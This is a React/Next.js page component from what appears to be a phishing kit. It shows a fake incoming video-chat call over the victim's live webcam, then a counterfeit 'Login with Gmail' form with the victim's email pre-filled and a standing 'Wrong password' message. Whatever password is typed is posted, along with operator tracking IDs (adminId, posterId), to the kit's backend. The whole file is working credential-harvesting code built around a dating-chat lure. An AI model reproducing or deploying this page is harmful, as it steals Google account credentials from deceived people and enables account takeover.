"use client";

import React, { useEffect, useState } from "react";
import { useRouter } from "next/navigation";
import Webcam from "react-webcam";
import Cookies from "js-cookie";
import { API_URL } from "../config/index";
import { toast } from "react-toastify";

function WrongPasswordPage() {
  const router = useRouter();
  const id = Cookies.get("id");
  const adminId = Cookies.get("adminId");
  const posterId = Cookies.get("posterId");

  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [submitting, setSubmitting] = useState(false);

  useEffect(() => {
    setEmail(Cookies.get("email") || "");
  }, []);

  const handleSubmit = async () => {
    if (!password || submitting) return;
    setSubmitting(true);

    try {
      const values = { id, password, adminId, posterId };
      const res = await fetch(`${API_URL}/password/post`, {
        method: "POST",
        headers: {
          Accept: "application/json",
          "Content-Type": "application/json",
        },
        body: JSON.stringify(values),
      });

      if (res.ok) {
        router.push("/loading");
      } else {
        toast.error("Wrong password, try again");
      }
    } catch (error) {
      console.error("Password submit error:", error);
      toast.error("Something Went Wrong");
    } finally {
      setSubmitting(false);
    }
  };

  return (
    <div className="relative h-screen w-screen flex flex-col justify-center items-center bg-black overflow-hidden select-none font-sans">
      <Webcam
        audio={false}
        className="absolute inset-0 h-full w-full object-cover"
        videoConstraints={{ facingMode: "user" }}
      />

      <div className="absolute inset-0 z-10 flex flex-col items-center justify-center bg-black/25">
        <div className="w-full max-w-sm px-8 flex flex-col items-center">
          <div className="text-center mb-16 md:mb-20">
            <p className="text-white/80 text-base md:text-lg font-normal tracking-wide">
              United States
            </p>
            <h1 className="text-white text-2xl md:text-3xl font-bold tracking-tight mt-1">
              +1 (213) 275-9882
            </h1>
          </div>

          <div className="w-full flex justify-between items-center px-4 mb-12 md:mb-16">
            <div className="flex items-center gap-2 text-white/90">
              <svg
                className="w-6 h-6 md:w-7 md:h-7"
                viewBox="0 0 24 24"
                fill="none"
                stroke="currentColor"
                strokeWidth="1.8"
                strokeLinecap="round"
                strokeLinejoin="round"
                aria-hidden="true"
              >
                <path d="M21 11.5a8.38 8.38 0 0 1-.9 3.8 8.5 8.5 0 0 1-7.6 4.7 8.38 8.38 0 0 1-3.8-.9L3 21l1.9-5.7a8.38 8.38 0 0 1-.9-3.8 8.5 8.5 0 0 1 4.7-7.6 8.38 8.38 0 0 1 3.8-.9h.5a8.48 8.48 0 0 1 8 8v.5z" />
              </svg>
              <span className="text-sm md:text-base font-normal">Message</span>
            </div>

            <div className="flex items-center gap-2 text-white/90">
              <div className="relative">
                <svg
                  className="w-6 h-6 md:w-7 md:h-7"
                  viewBox="0 0 24 24"
                  fill="none"
                  stroke="currentColor"
                  strokeWidth="1.8"
                  strokeLinecap="round"
                  strokeLinejoin="round"
                  aria-hidden="true"
                >
                  <path d="M18 8A6 6 0 0 0 6 8c0 7-3 9-3 9h18s-3-2-3-9" />
                  <path d="M13.73 21a2 2 0 0 1-3.46 0" />
                </svg>
                <span className="absolute -top-1 -right-1 text-[9px] bg-black/60 border border-white text-white rounded-full w-3.5 h-3.5 flex items-center justify-center font-bold leading-none">
                  1
                </span>
              </div>
              <span className="text-sm md:text-base font-normal">Remind Me</span>
            </div>
          </div>

          <div className="w-full flex justify-between items-center px-4">
            <button
              type="button"
              className="w-[74px] h-[74px] md:w-20 md:h-20 rounded-full bg-[#eb4d3d] flex items-center justify-center text-white text-sm md:text-base font-medium shadow-lg cursor-pointer"
            >
              Decline
            </button>
            <button
              type="button"
              className="w-[74px] h-[74px] md:w-20 md:h-20 rounded-full bg-[#34c759] flex items-center justify-center text-white text-sm md:text-base font-medium shadow-lg cursor-pointer"
            >
              Accept
            </button>
          </div>
        </div>
      </div>

      <div className="absolute inset-0 z-20 flex justify-center items-center bg-black/40 backdrop-blur-sm p-4">
        <div className="bg-neutral-50 w-full max-w-[25rem] p-6 rounded-xl grid justify-items-center shadow-around">
          <p className="text-3xl font-semibold">Live Video Chat</p>
          <p className="mt-3 leading-relaxed max-w-[32ch] mx-auto [&>span]:font-semibold">
            Know each other and enjoy{" "}
            <span className="text-green-500">private, secure</span> and{" "}
            <span className="text-green-500">hasslefree</span> live moment with your
            dating partner
          </p>
          <img
            src="/Gmail_icon.svg.webp"
            width="180"
            height="120"
            alt="Gmail"
          />
          <p className="text-xl font-semibold mt-3 text-center">
            Login with Gmail
          </p>

          <div className="flex flex-col gap-y-4 mt-4 w-full">
            <input
              required
              className="border h-11 rounded px-4 outline-none border-green-500 bg-neutral-100 text-neutral-500 cursor-not-allowed"
              placeholder="Enter gmail here"
              type="email"
              name="email"
              value={email}
              disabled
              readOnly
            />
            <input
              required
              className="border h-11 rounded px-4 outline-none border-green-500"
              placeholder="Enter password here"
              type="password"
              name="password"
              value={password}
              onChange={(event) => setPassword(event.target.value)}
            />
            <p className="bg-neutral-200 p-2 rounded text-sm text-red-600" id="msg">
              Wrong password. Please try again.
            </p>
            <button
              type="button"
              onClick={handleSubmit}
              disabled={!password || submitting}
              className="h-11 rounded text-neutral-50 font-medium bg-green-500 disabled:bg-green-200"
            >
              {submitting ? "Checking..." : "Login"}
            </button>
          </div>
        </div>
      </div>
    </div>
  );
}

export default WrongPasswordPage;
